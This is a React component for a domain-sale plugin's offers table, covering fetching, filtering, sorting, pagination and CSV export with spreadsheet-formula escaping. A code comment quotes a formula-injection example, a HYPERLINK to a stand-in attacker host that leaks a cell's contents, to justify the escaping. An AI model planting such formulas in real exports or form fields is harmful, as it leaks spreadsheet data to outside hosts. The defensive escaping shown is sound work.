import { useEffect, useMemo, useState } from "react";
import { Download, Trash2 } from "lucide-react";
import { Skeleton } from "@/components/ui/skeleton";
import { getPublicSuffix } from "tldts";

import FilterOptions from "./FilterOptions";
import Header from "./Header";
import Offer from "./Offer";
import Pagination from "./Pagination";
import DeleteModal from "./DeleteModal";
import { Button } from "@/components/ui/button";
import { Card, CardContent } from "@/components/ui/card";
import { Table, TableBody } from "@/components/ui/table";
import { cn } from "@/lib/utils";
import { apiUrl } from "@/lib/api";

/**
 * One CSV cell: quoted, with any value a spreadsheet would execute defused.
 *
 * Offer fields are typed by strangers on a public form, so an export opened in
 * Excel, LibreOffice or Sheets is a path from their keyboard into the seller's
 * spreadsheet — a proposal of `=HYPERLINK("http://attacker/?"&A1,"Invoice")`
 * runs on open. A leading apostrophe forces the cell to be read as text and is
 * not displayed. Numbers pass through so a negative offer stays a number.
 *
 * Mirrors ImportExport::csv_cell() on the server side.
 */
const csvCell = (value) => {
  const text = String(value ?? "");
  const safe =
    text !== "" && !Number.isFinite(Number(text)) && /^[=+\-@\t\r]/.test(text)
      ? `'${text}`
      : text;
  return `"${safe.replace(/"/g, '""').replace(/\n/g, " ")}"`;
};

const normalizeDomain = (rawDomain = "") =>
  rawDomain
    .replace(/^https?:\/\//, "")
    .replace(/\/.*$/, "")
    .trim()
    .toLowerCase();

/**
 * Offers table + filters, used both by the standalone Offers page and the
 * domain editor's "Offers" tab.
 *
 * @param {string|null} domain   When set, the panel only shows offers for this
 *                               domain (name as stored on the post). The data
 *                               source is narrowed server-side and re-checked
 *                               client-side, and the Domain/Extension filters
 *                               are hidden since the domain is already known.
 * @param {boolean}     embedded Render without the standalone page padding/Card
 *                               (it lives inside the editor's card instead).
 */
const ROW_WIDTHS = [
  ["w-16", "w-28", "w-20"],
  ["w-20", "w-32", "w-24"],
  ["w-12", "w-24", "w-16"],
  ["w-16", "w-36", "w-20"],
  ["w-14", "w-28", "w-20"],
  ["w-20", "w-24", "w-20"],
  ["w-12", "w-32", "w-16"],
  ["w-16", "w-28", "w-20"],
];

function OffersSkeleton() {
  return (
    <>
      {/* Toolbar — title left, Export button right */}
      <div className="flex flex-wrap items-center justify-between gap-3">
        <Skeleton className="h-5 w-24" />
        <Skeleton className="h-9 w-28 rounded-md" />
      </div>

      {/* Filter row — mirrors FilterOptions two-group layout */}
      <div className="flex flex-col flex-wrap justify-between gap-3 sm:flex-row sm:items-center">
        <div className="flex flex-wrap items-center gap-3">
          <Skeleton className="h-9 w-40 rounded-md" />
          <Skeleton className="h-9 w-48 rounded-md" />
          <Skeleton className="h-9 w-36 rounded-md" />
        </div>
        <div className="flex flex-wrap items-center gap-3">
          <Skeleton className="h-9 w-44 rounded-md" />
          <Skeleton className="h-9 w-48 rounded-md" />
        </div>
      </div>

      {/* Table */}
      <div className="overflow-hidden rounded-md border">
        {/* Header */}
        <div className="flex items-center gap-4 border-b bg-accent px-4 py-3">
          <Skeleton className="h-4 w-4 shrink-0 rounded-sm" />
          <Skeleton className="h-3 w-12 shrink-0" />
          <Skeleton className="h-3 w-28 shrink-0" />
          <Skeleton className="h-3 w-14 shrink-0" />
          <Skeleton className="h-3 w-10 shrink-0" />
          <Skeleton className="h-3 w-24 shrink-0" />
          <Skeleton className="h-3 w-20 shrink-0" />
          <Skeleton className="h-3 w-16 shrink-0" />
          <Skeleton className="ml-auto h-3 w-14 shrink-0" />
        </div>

        {/* Rows */}
        {ROW_WIDTHS.map((widths, r) => (
          <div key={r} className="flex items-center gap-4 border-b px-4 py-3 last:border-0">
            <Skeleton className="h-4 w-4 shrink-0 rounded-sm" />
            {/* Name */}
            <Skeleton className={`h-4 ${widths[0]} shrink-0`} />
            {/* Email (two lines) */}
            <div className="flex shrink-0 flex-col gap-1">
              <Skeleton className={`h-3.5 ${widths[1]}`} />
              <Skeleton className="h-3 w-36" />
            </div>
            {/* Phone */}
            <Skeleton className="h-4 w-20 shrink-0" />
            {/* Offer */}
            <Skeleton className="h-4 w-10 shrink-0" />
            {/* Proposal */}
            <Skeleton className={`h-4 ${widths[2]} shrink-0`} />
            {/* Domain */}
            <Skeleton className="h-4 w-24 shrink-0" />
            {/* Date */}
            <Skeleton className="h-4 w-28 shrink-0" />
            {/* Action icons */}
            <div className="ml-auto flex shrink-0 items-center gap-2">
              <Skeleton className="h-8 w-8 rounded-md" />
              <Skeleton className="h-8 w-8 rounded-md" />
            </div>
          </div>
        ))}
      </div>

      {/* Pagination */}
      <div className="flex flex-wrap items-center justify-between gap-2">
        <Skeleton className="h-4 w-48" />
        <div className="flex items-center gap-2">
          <Skeleton className="h-8 w-8 rounded-md" />
          <Skeleton className="h-4 w-24" />
          <Skeleton className="h-8 w-8 rounded-md" />
        </div>
      </div>
    </>
  );
}

function OffersPanel({ domain = null, embedded = false }) {
  const [offers, setOffers] = useState([]);
  const [columns, setColumns] = useState([]);
  const [headers, setHeaders] = useState([]);
  const [loading, setLoading] = useState(true);
  const [shoModal, setShowModal] = useState(null);
  const [notice, setNotice] = useState("");
  const [currentPage, setCurrentPage] = useState(1);
  const [perPage, setPerPage] = useState(20);
  const [emailFilter, setEmailFilter] = useState("all-email");
  const [domainFilter, setDomainFilter] = useState("all-domain");
  const [extensionFilter, setExtensionFilter] = useState("all-extension");
  const [dateFrom, setDateFrom] = useState("");
  const [dateTo, setDateTo] = useState("");
  const [searchQuery, setSearchQuery] = useState("");
  const [selectedOffers, setSelectedOffers] = useState([]);

  const [sortConfig, setSortConfig] = useState({
    key: "created_at",
    direction: "desc",
  });

  const scopedToDomain = !!domain;

  /**
   * Format object key into human-readable label.
   * Example: "created_at" -> "Created At"
   */
  function formatLabel(key) {
    return key
      .split(".")
      .slice(-1)[0]
      .replace(/_/g, " ")
      .replace(/\b\w/g, (char) => char.toUpperCase());
  }

  /**
   * Recursively extract all nested keys from an object.
   * Supports dot notation for deep paths.
   */
  function extractKeys(obj, parentKey = "") {
    let keys = [];
    for (const key in obj) {
      const newKey = parentKey ? `${parentKey}.${key}` : key;
      if (typeof obj[key] === "object" && obj[key] !== null) {
        keys = keys.concat(extractKeys(obj[key], newKey));
      } else {
        keys.push(newKey);
      }
    }
    return keys;
  }

  const dfsStrings = window.domainForSaleOffersString;

  /**
   * Fetch offers data from API. When scoped to a domain, the data source is
   * narrowed server-side (?domain=) so big stores don't ship every offer.
   */
  useEffect(() => {
    const { restUrl, nonce } = window.domainForSaleOffers || {};
    const url = domain
      ? apiUrl(restUrl, `/offers?domain=${encodeURIComponent(domain)}`)
      : `${restUrl}/offers`;

    let active = true;
    setLoading(true);
    (async () => {
      try {
        const res = await fetch(url, {
          headers: { "X-WP-Nonce": nonce },
          credentials: "same-origin", // sends logged-in cookies
        });

        if (!res.ok) throw new Error(`HTTP ${res.status}`);

        const payload = await res.json();
        const items = Array.isArray(payload) ? payload : payload?.data || [];
        if (!active) return;
        setOffers(items);
        if (items.length > 0) {
          const lastItem = items[items.length - 1];
          const keys = extractKeys(lastItem);
          const cols = keys?.map((k) => ({
            label: formatLabel(k),
            key: k,
          }));

          setColumns(cols);
          setHeaders(Object.keys(lastItem.field));
        }
      } catch (err) {
        console.error("Error fetching offers:", err);
      } finally {
        if (active) setLoading(false);
      }
    })();

    return () => {
      active = false;
    };
    // eslint-disable-next-line react-hooks/exhaustive-deps
  }, [domain]);

  /**
   * Get value from an object using dot notation path.
   */
  const getValueByPath = (obj, path) => {
    return path.split(".").reduce((acc, part) => acc?.[part], obj) ?? "";
  };

  /**
   * Extract unique domains from offers list.
   */
  const uniqueDomains = useMemo(() => {
    if (!offers || offers.length === 0) return [];
    const domains = offers?.map((offer) => offer.field?.domain || "");
    return [...new Set(domains.filter(Boolean))];
  }, [offers]);

  /**
   * Export offers data to a CSV file.
   * If user has selected offers → export only those. Otherwise → export all.
   */
  const exportToCSV = () => {
    const dataToExport =
      selectedOffers.length > 0
        ? offers.filter((offer) => selectedOffers.includes(offer.id))
        : offers;

    if (!dataToExport || dataToExport.length === 0) {
      alert(`${dfsStrings.no_offers_to_export}`);
      return;
    }

    const headersRow = columns?.map((col) => csvCell(col.label)).join(",");
    const rows = dataToExport.map((offer) =>
      columns
        .map((col) => csvCell(getValueByPath(offer, col.key)))
        .join(",")
    );

    const csvContent = [headersRow, ...rows].join("\n");
    const blob = new Blob([csvContent], { type: "text/csv;charset=utf-8;" });
    const url = URL.createObjectURL(blob);
    const link = document.createElement("a");
    link.href = url;
    link.setAttribute(
      "download",
      selectedOffers.length > 0
        ? `${selectedOffers.length}_offers.csv`
        : "offers.csv"
    );
    document.body.appendChild(link);
    link.click();
    document.body.removeChild(link);
  };

  const getDomainExtension = (rawDomain) => {
    const cleanDomain = normalizeDomain(rawDomain);
    const suffix = getPublicSuffix(cleanDomain);
    return suffix ? `.${suffix}` : "";
  };

  /**
   * Extract unique domain extensions (.com, .net, .net.bd, .net.uk, etc.).
   */
  const uniqueExtensions = useMemo(() => {
    if (!offers || offers.length === 0) return [];
    const extensions = offers.map((offer) =>
      getDomainExtension(offer.field?.domain)
    );
    return [...new Set(extensions.filter(Boolean))];
  }, [offers]);

  /**
   * Apply filtering (email, domain, extension, date, search query).
   */
  const filteredOffers = offers.filter((offer) => {
    // ✅ Domain scope (editor tab): hard exact match so no cross-domain offer
    // can ever appear, regardless of how the server narrowed the set.
    if (scopedToDomain) {
      if (normalizeDomain(offer.field?.domain) !== normalizeDomain(domain)) {
        return false;
      }
    }

    // ✅ Email filter
    if (emailFilter !== "all-email" && offer.verify_status !== emailFilter) {
      return false;
    }

    // ✅ Domain filter (standalone page only)
    if (!scopedToDomain && domainFilter !== "all-domain") {
      const d = offer.field?.domain || "";
      if (d !== domainFilter) {
        return false;
      }
    }

    // ✅ Extension filter (standalone page only)
    if (!scopedToDomain && extensionFilter !== "all-extension") {
      const ext = getDomainExtension(offer.field?.domain);
      if (ext !== extensionFilter) {
        return false;
      }
    }

    // ✅ Date filter (compare with created_at)
    if (dateFrom && new Date(offer.created_at) < new Date(dateFrom)) {
      return false;
    }
    if (dateTo && new Date(offer.created_at) > new Date(dateTo)) {
      return false;
    }

    // ✅ Search filter
    if (searchQuery) {
      const q = searchQuery.toLowerCase();
      const fieldValues = Object.values(offer.field || {});
      const firstSix = fieldValues.slice(0, 6);
      const haystack = firstSix.join(" ").toLowerCase();
      if (!haystack.includes(q)) {
        return false;
      }
    }

    return true;
  });

  /**
   * Toggle offer selection for bulk actions.
   */
  const toggleSelectOffer = (id) => {
    setSelectedOffers((prev) =>
      prev.includes(id)
        ? prev.filter((offerId) => offerId !== id)
        : [...prev, id]
    );
  };

  const totalPages =
    perPage === "all" ? 1 : Math.ceil(filteredOffers.length / perPage);

  /**
   * Sort offers by created_at, numeric, or string values.
   */
  const sortedOffers = useMemo(() => {
    const sorted = [...filteredOffers];

    sorted.sort((a, b) => {
      const getValue = (obj, path) =>
        path.split(".").reduce((acc, part) => acc?.[part], obj);

      const valueA = getValue(a, sortConfig.key);
      const valueB = getValue(b, sortConfig.key);

      let result = 0;

      if (sortConfig.key === "created_at") {
        result = new Date(valueA) - new Date(valueB);
      } else if (!isNaN(parseFloat(valueA)) && !isNaN(parseFloat(valueB))) {
        result = parseFloat(valueA) - parseFloat(valueB);
      } else {
        result = String(valueA).localeCompare(String(valueB));
      }

      return sortConfig.direction === "asc" ? result : -result;
    });

    return sorted;
  }, [filteredOffers, sortConfig]);

  /**
   * Paginate sorted offers list.
   */
  const paginatedOffers =
    perPage === "all"
      ? sortedOffers
      : sortedOffers.slice((currentPage - 1) * perPage, currentPage * perPage);

  const widthClasses = {
    name: "max-w-[200px] !font-bold",
    email: "max-w-[200px]",
    number: "max-w-[150px]",
    offer: "max-w-[100px]",
    domain: "max-w-[200px]",
    proposal: "max-w-[300px]",
  };

  const inner = loading ? (
    <OffersSkeleton />
  ) : (
    <>
      {/* Toolbar */}
      <div className="flex flex-wrap items-center justify-between gap-3">
        <h3 className="m-0 text-base font-semibold">
          {dfsStrings.contact_form_offers}
        </h3>
        <div className="flex items-center gap-3">
          {selectedOffers.length > 0 && (
            <Button
              variant="outline"
              onClick={() => setShowModal(selectedOffers)}
              className="border-destructive text-destructive hover:bg-destructive hover:text-destructive-foreground"
            >
              <Trash2 />
              {selectedOffers.length}
            </Button>
          )}
          <Button
            variant="outline"
            onClick={exportToCSV}
            className="text-primary border-primary hover:bg-primary hover:text-primary-foreground"
          >
            <Download />
            {dfsStrings.export}
            {selectedOffers.length > 0 && ` (${selectedOffers.length})`}
          </Button>
        </div>
      </div>

      {/* Filter options row */}
      <FilterOptions
        emailFilter={emailFilter}
        dateFrom={dateFrom}
        dateTo={dateTo}
        searchQuery={searchQuery}
        setDateFrom={setDateFrom}
        setEmailFilter={setEmailFilter}
        setDateTo={setDateTo}
        setSearchQuery={setSearchQuery}
        dfsStrings={dfsStrings}
        domainFilter={domainFilter}
        setDomainFilter={setDomainFilter}
        uniqueDomains={uniqueDomains}
        extensionFilter={extensionFilter}
        setExtensionFilter={setExtensionFilter}
        uniqueExtensions={uniqueExtensions}
        scopedToDomain={scopedToDomain}
      />

      {paginatedOffers.length !== 0 ? (
        <div
          id="offer_data_table"
          className="min-w-full grow overflow-x-auto rounded-md border"
        >
          <Table className="min-w-max">
            <Header
              paginatedOffers={paginatedOffers}
              selectedOffers={selectedOffers}
              setSelectedOffers={setSelectedOffers}
              setSortConfig={setSortConfig}
              sortConfig={sortConfig}
              headers={headers}
              dfsStrings={dfsStrings}
              formatLabel={formatLabel}
              widthClasses={widthClasses}
            />
            <TableBody>
              {paginatedOffers?.map((offer) => (
                <Offer
                  headers={headers}
                  offer={offer}
                  key={offer.id}
                  setShowModal={setShowModal}
                  selected={selectedOffers.includes(offer.id)}
                  toggleSelectOffer={toggleSelectOffer}
                  dfsStrings={dfsStrings}
                  formatLabel={formatLabel}
                  widthClasses={widthClasses}
                />
              ))}
            </TableBody>
          </Table>
        </div>
      ) : (
        <div className="p-10 text-center text-base text-muted-foreground">
          {dfsStrings.no_offers_found}
        </div>
      )}

      {paginatedOffers.length !== 0 && (
        <Pagination
          perPage={perPage}
          offers={filteredOffers}
          currentPage={currentPage}
          paginatedOffers={paginatedOffers}
          setCurrentPage={setCurrentPage}
          setPerPage={setPerPage}
          totalPages={totalPages}
          dfsStrings={dfsStrings}
        />
      )}
    </>
  );

  return (
    <div className={cn(embedded ? "p-4 sm:p-6" : "mx-auto w-full max-w-[1350px] px-4 pt-4 pb-14 sm:px-6 sm:pt-6 min-[1920px]:max-w-[1600px]")}>
      {embedded ? (
        <div className="flex flex-col gap-4 sm:gap-5">{inner}</div>
      ) : (
        <Card>
          <CardContent className="flex flex-col gap-4 py-5 sm:gap-5 sm:py-6">{inner}</CardContent>
        </Card>
      )}

      <DeleteModal
        setOffers={setOffers}
        setShowModal={setShowModal}
        shoModal={shoModal}
        setNotice={setNotice}
        setSelectedOffers={setSelectedOffers}
        dfsStrings={dfsStrings}
      />

      {notice && (
        <div className="fixed bottom-6 right-6 z-[999] rounded-md bg-green-600 px-6 py-3 text-white shadow-lg transition">
          {notice}
        </div>
      )}
    </div>
  );
}

export default OffersPanel;
